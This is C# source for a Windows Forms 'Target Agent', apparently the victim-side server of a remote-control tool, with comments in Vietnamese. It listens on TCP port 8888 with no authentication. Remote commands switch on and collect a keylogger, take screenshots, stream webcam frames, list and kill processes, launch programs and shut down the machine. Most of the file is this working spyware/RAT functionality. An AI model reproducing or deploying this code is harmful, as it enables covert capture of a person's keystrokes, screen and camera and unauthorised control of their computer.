using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;
using TargerServer.Services;
using TargetServer.Services;


namespace TargetServer
{
    public class TargetServerForm : Form
    {


        private readonly Dictionary<string, string> _appDictionary = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
                {
                    // --- 1. LỆNH CMD (Tự thêm cmd /k để không bị tắt) ---
                    { "ip", "cmd /k ipconfig /all" },
                    { "ipconfig", "cmd /k ipconfig /all" },
                    { "ping", "cmd /k ping google.com" },
                    { "cmd", "cmd /k echo Hello Admin!" },
                    { "dir", "cmd /k dir" },
                    { "info", "cmd /k systeminfo" },

                    // --- 2. WINDOWS STORE & UWP APPS (Dùng URI) ---
                    { "store", "ms-windows-store://home" },
                    { "camera", "microsoft.windows.camera:" },
                    { "cam", "microsoft.windows.camera:" },
                    { "photo", "ms-photos:" },
                    { "setting", "ms-settings:" },
                    { "calc", "calc.exe" },
                    { "paint", "mspaint.exe" },

                    // --- 3. TRÌNH DUYỆT & WEB ---
                    { "chrome", "chrome.exe" },
                    { "edge", "msedge.exe" },
                    { "fox", "firefox.exe" },
                    { "coc", "coc_coc_browser.exe" },
                    { "gg", "https://google.com" },
                    { "yt", "https://youtube.com" },
                    { "fb", "https://facebook.com" },

                    // --- 4. OFFICE & TOOLS ---
                    { "word", "winword.exe" },
                    { "excel", "excel.exe" },
                    { "power", "powerpnt.exe" },
                    { "note", "notepad.exe" },
                    { "task", "taskmgr.exe" },
                    { "reg", "regedit.exe" },
                    { "shot", "snippingtool.exe" }
                };

        // ... _appDictionary cũ ở trên ...

// --- TỪ ĐIỂN TÊN PROCESS ĐỂ TẮT (Key = Tên ngắn, Value = Tên trong Task Manager) ---
private readonly Dictionary<string, string> _killDictionary = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
{
    // --- 1. UWP APPS (CÁI NÀY QUAN TRỌNG NHẤT) ---
    { "camera", "WindowsCamera" },
    { "cam", "WindowsCamera" },
    { "store", "WinStore.App" },
    { "setting", "SystemSettings" },
    { "settings", "SystemSettings" },
    { "photo", "Microsoft.Photos" },
    { "photos", "Microsoft.Photos" },
    { "calc", "Calculator" }, // Hoặc CalculatorApp
    { "paint", "mspaint" },

    // --- 2. OFFICE ---
    { "word", "winword" },
    { "excel", "excel" },
    { "power", "powerpnt" },
    { "ppt", "powerpnt" },
    { "access", "msaccess" },

    // --- 3. BROWSERS ---
    { "chrome", "chrome" },
    { "edge", "msedge" },
    { "fox", "firefox" },
    { "coc", "coc_coc_browser" },
    { "coccoc", "coc_coc_browser" },
    { "brave", "brave" },

    // --- 4. SYSTEM & TOOLS ---
    { "task", "taskmgr" },
    { "cmd", "cmd" },
    { "note", "notepad" },
    { "notepad", "notepad" },
    { "reg", "regedit" },
    { "shot", "snippingtool" },
    { "zalo", "zalo" },
    { "tele", "Telegram" }
};
        // ==========================================
        // 1. BIẾN TOÀN CỤC
        // ==========================================
        private TcpListener _listener;
        private bool _isRunning = false;

        // Keylogger
        private bool _isKeylogging = false;
        private StringBuilder _logBuffer = new StringBuilder();

        // Webcam
        private string _latestCamFrame = "";

        // UI Controls
        private Button btnStart;
        private TextBox txtLog;
        private Label lblIp;

        // ==========================================
        // 2. KHỞI TẠO (CONSTRUCTOR)
        // ==========================================
        public TargetServerForm()
        {
            this.Text = "Target Agent";
            this.Size = new Size(500, 480);
            this.StartPosition = FormStartPosition.CenterScreen;
            // --- UI SETUP ---
            btnStart = new Button();
            btnStart.Text = "🔴 START SERVER (8888)";
            btnStart.Location = new Point(20, 20);
            btnStart.Size = new Size(440, 50);
            btnStart.BackColor = Color.LightPink;
            btnStart.Font = new Font("Arial", 12, FontStyle.Bold);
            btnStart.Click += BtnStart_Click;
            lblIp = new Label();
            lblIp.Text = "IP: " + GetLocalIPAddress();
            lblIp.Location = new Point(20, 80);
            lblIp.AutoSize = true;
            lblIp.Font = new Font("Arial", 10, FontStyle.Bold);
            lblIp.ForeColor = Color.Blue;
            txtLog = new TextBox();
            txtLog.Multiline = true;
            txtLog.Location = new Point(20, 110);
            txtLog.Size = new Size(440, 310);
            txtLog.ScrollBars = ScrollBars.Vertical;
            txtLog.ReadOnly = true;
            txtLog.BackColor = Color.Black;
            txtLog.ForeColor = Color.Lime;
            this.Controls.Add(btnStart);
            this.Controls.Add(lblIp);
            this.Controls.Add(txtLog);

            // --- EVENT HANDLERS ---
            SimpleKeylogger.OnKeyPressed += (k) => 
            {
                if (_isKeylogging)
                {
                    lock (_logBuffer)
                    {
                        ProcessSmartKey(k);
                    }
                }
            };

            WebcamStreamer.OnFrameCaptured += (b64) => 
            { 
                _latestCamFrame = b64; 
            };
        }

        // ==========================================
        // 3. HÀM QUAN TRỌNG NHẤT: DỌN DẸP KHI TẮT
        // ==========================================
        protected override void OnFormClosing(FormClosingEventArgs e)
        {
            // 1. Ngắt Keylogger (Trả lại driver bàn phím/touchpad)
            SimpleKeylogger.Stop();

            // 2. Ngắt Webcam (Giải phóng Camera)
            WebcamStreamer.Stop();

            // 3. Ngắt Server
            _isRunning = false;
            if (_listener != null)
            {
                try 
                { 
                    _listener.Stop(); 
                } 
                catch { }
            }

            base.OnFormClosing(e);
        }

        // ==========================================
        // 4. LOGIC KEYLOGGER
        // ==========================================
        private void ProcessSmartKey(string key)
        {
            if (key.Contains("Back") || key == "\b")
            {
                if (_logBuffer.Length > 0) _logBuffer.Length--;
                return;
            }
            if (key.Contains("Enter") || key == "\r" || key == "\n")
            {
                _logBuffer.AppendLine();
                return;
            }
            if (key == "[Space]") 
            { 
                _logBuffer.Append(" "); 
                return; 
            }
            if (key == "[Tab]") 
            { 
                _logBuffer.Append("\t"); 
                return; 
            }
            if (key.StartsWith("[") && key.EndsWith("]") && key.Length > 2) return;
            
            _logBuffer.Append(key);
        }

        // ==========================================
        // 5. SERVER CORE
        // ==========================================
        private void BtnStart_Click(object sender, EventArgs e)
        {
            if (_isRunning) return;
            try
            {
                _listener = new TcpListener(IPAddress.Any, 8888);
                _listener.Start();
                _isRunning = true;
                
                btnStart.Text = "🟢 SERVER RUNNING...";
                btnStart.BackColor = Color.LightGreen;
                btnStart.Enabled = false;

                new Thread(ListenLoop) { IsBackground = true }.Start(); 
                SimpleKeylogger.Start();

                Thread serverThread = new Thread(ListenLoop);
                serverThread.IsBackground = true;
                serverThread.Start();

                Log(">> Server started. Waiting for connection...");
            }
            catch (Exception ex)
            {
                MessageBox.Show(ex.Message);
            }
        }

        private void ListenLoop()
        {
            if (_listener == null) return;
            while (_isRunning)
            {
                try
                {
                    TcpClient client = _listener.AcceptTcpClient();
                    new Thread(() => HandleClient(client)) { IsBackground = true }.Start();
                }
                catch { }
            }
        }

        private void HandleClient(TcpClient client)
        {
            try
            {
                using (NetworkStream stream = client.GetStream())
                {
                    byte[] buffer = new byte[1024 * 100];
                    int bytesRead = stream.Read(buffer, 0, buffer.Length);
                    if (bytesRead > 0)
                    {
                        string req = Encoding.UTF8.GetString(buffer, 0, bytesRead).Trim();
                        string res = ExecuteCommand(req);
                        byte[] data = Encoding.UTF8.GetBytes(res);
                        stream.Write(data, 0, data.Length);
                        stream.Flush();
                    }
                }
            }
            catch { }
            finally { client.Close(); }
        }

        // ==========================================
        // 6. XỬ LÝ LỆNH (FULL COMMANDS)
        // ==========================================
        private string ExecuteCommand(string fullCmd)
        {
            try
            {
                string[] parts = fullCmd.Split(new char[] { ':' }, 2);
                string cmd = parts[0].ToUpper().Trim();
                string arg = parts.Length > 1 ? parts[1].Trim() : "";
                switch (cmd)
                {
                    case "KEYLOG_HOOK": _isKeylogging = true; return "OK";
                    case "KEYLOG_UNHOOK": _isKeylogging = false; return "OK";
                    case "KEYLOG_CLEAR": lock (_logBuffer) { _logBuffer.Clear(); } return "OK";
                    case "GET_KEYLOG": lock (_logBuffer) { return _logBuffer.Length == 0 ? "EMPTY" : _logBuffer.ToString(); }
                    case "START_PROCESS":
                        return RunSmartProcess(arg);
                    case "LIST_RUNNING_APPS": return GetRunningApps();
                    case "LIST_INSTALLED_APPS": return GetInstalledAppsFromStartMenu();
                    case "LIST_PROCESS":
                        StringBuilder sb = new StringBuilder();
                        foreach (Process p in Process.GetProcesses()) sb.AppendLine(p.Id + " | " + p.ProcessName);
                        return sb.ToString();
                    case "SHUTDOWN": Process.Start("shutdown", "/s /t " + arg); return "OK";
                    case "RESTART": Process.Start("shutdown", "/r /t " + arg); return "OK";
                    case "SLEEP": Application.SetSuspendState(PowerState.Suspend, true, true); return "OK";
                    case "CANCEL_SHUTDOWN": Process.Start("shutdown", "/a"); return "OK";
                    
                    case "SCREENSHOT": return CaptureScreenBase64();
                    case "CAM_START": WebcamStreamer.Start(); return "OK";
                    case "CAM_STOP": WebcamStreamer.Stop(); return "OK";
                    case "GET_CAM_FRAME": return string.IsNullOrEmpty(_latestCamFrame) ? "EMPTY" : _latestCamFrame;
                    case "TEST": return "OK";
                    case "KILL_PROCESS":
                            try
                            {
                                string target = arg.Trim(); // Lấy tên người dùng nhập (VD: "word")
                                bool killed = false;

                                // --- BƯỚC 1: KIỂM TRA TỪ ĐIỂN KILL ---
                                // Nếu nhập "word" -> tự đổi thành "winword"
                                if (_killDictionary.ContainsKey(target))
                                {
                                    target = _killDictionary[target];
                                }

                                // --- BƯỚC 2: XỬ LÝ THEO PID HOẶC TÊN ---
                                
                                // A. Nếu là số ID (PID)
                                if (int.TryParse(target, out int pid))
                                {
                                    try 
                                    { 
                                        Process.GetProcessById(pid).Kill(); 
                                        killed = true; 
                                    } 
                                    catch { }
                                }
                                // B. Nếu là Tên Process
                                else
                                {
                                    // Tự động xóa đuôi .exe nếu thừa (VD: notepad.exe -> notepad)
                                    if (target.ToLower().EndsWith(".exe"))
                                    {
                                        target = target.Substring(0, target.Length - 4);
                                    }

                                    // Tìm và diệt tất cả process trùng tên
                                    var procs = Process.GetProcessesByName(target);
                                    
                                    // Fix riêng cho Calculator (vì nó có thể là Calculator hoặc CalculatorApp tùy win)
                                    if (procs.Length == 0 && target.Equals("Calculator", StringComparison.OrdinalIgnoreCase))
                                        procs = Process.GetProcessesByName("CalculatorApp");

                                    foreach (var p in procs)
                                    {
                                        try { p.Kill(); killed = true; } catch { }
                                    }
                                }

                                if (killed) return "OK: Killed " + target;
                                else return "FAIL: Not found " + target;
                            }
                            catch (Exception ex)
                            {
                                return "ERR_KILL: " + ex.Message;
                            }
                    default: return "UNKNOWN";
                }
            }
            catch (Exception ex) { return "SYS_ERR: " + ex.Message; }
        }

        // ==========================================
        // 7. CÁC HÀM HỖ TRỢ
        // ==========================================
        private string GetRunningApps()
        {
            StringBuilder sb = new StringBuilder();
            foreach (Process p in Process.GetProcesses())
                if (!string.IsNullOrEmpty(p.MainWindowTitle)) sb.AppendLine(p.Id + " | " + p.ProcessName + " | " + p.MainWindowTitle);
            return sb.ToString();
        }

        private string GetInstalledAppsFromStartMenu()
        {
            StringBuilder sb = new StringBuilder();
            try
            {
                string common = Environment.GetFolderPath(Environment.SpecialFolder.CommonStartMenu);
                string user = Environment.GetFolderPath(Environment.SpecialFolder.StartMenu);
                List<string> files = new List<string>();
                if (Directory.Exists(common)) files.AddRange(Directory.GetFiles(common, "*.lnk", SearchOption.AllDirectories));
                if (Directory.Exists(user)) files.AddRange(Directory.GetFiles(user, "*.lnk", SearchOption.AllDirectories));
                foreach (string f in files) sb.AppendLine(Path.GetFileNameWithoutExtension(f) + " | " + f);
            }
            catch { sb.AppendLine("Error scanning apps"); }
            return sb.ToString();
        }

        private string CaptureScreenBase64()
        {
            try
            {
                Rectangle b = Screen.PrimaryScreen.Bounds;
                using (Bitmap m = new Bitmap(b.Width, b.Height))
                {
                    using (Graphics g = Graphics.FromImage(m)) g.CopyFromScreen(Point.Empty, Point.Empty, b.Size);
                    using (MemoryStream s = new MemoryStream()) { m.Save(s, ImageFormat.Jpeg); return Convert.ToBase64String(s.ToArray()); }
                }
            }
            catch { return "ERR"; }
        }

        private string GetLocalIPAddress() { try { var h = Dns.GetHostEntry(Dns.GetHostName()); foreach (var i in h.AddressList) if (i.AddressFamily == AddressFamily.InterNetwork) return i.ToString(); } catch { } return "Unknown"; }
        private void Log(string msg) { if (txtLog.InvokeRequired) txtLog.Invoke(new Action(() => Log(msg))); else txtLog.AppendText(msg + Environment.NewLine); }

        private string RunSmartProcess(string input)
{
    try
    {
        if (string.IsNullOrWhiteSpace(input)) return "ERR: Empty";

        string target = input;
        string args = "";

        // 1. Kiểm tra trong từ điển
        if (_appDictionary.ContainsKey(input))
        {
            string mapped = _appDictionary[input];
            
            // Xử lý đặc biệt cho lệnh cmd (VD: "cmd /k ipconfig")
            if (mapped.StartsWith("cmd "))
            {
                target = "cmd.exe";
                args = mapped.Substring(4); // Lấy phần sau chữ "cmd "
            }
            else
            {
                target = mapped;
            }
        }

        // 2. Cấu hình Process
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = target;
        psi.Arguments = args;
        psi.UseShellExecute = true; // BẮT BUỘC TRUE ĐỂ MỞ ĐƯỢC LINK/STORE/APP

        // 3. Xử lý thư mục làm việc (nếu là file exe thật)
        try
        {
            if (!target.StartsWith("http") && !target.Contains(":") && Path.IsPathRooted(target) && File.Exists(target))
            {
                psi.WorkingDirectory = Path.GetDirectoryName(target);
            }
        }
        catch { }

        Process.Start(psi);
        return "STARTED: " + target;
    }
    catch (Exception ex)
    {
        return "ERR_RUN: " + ex.Message;
    }
}
    }
}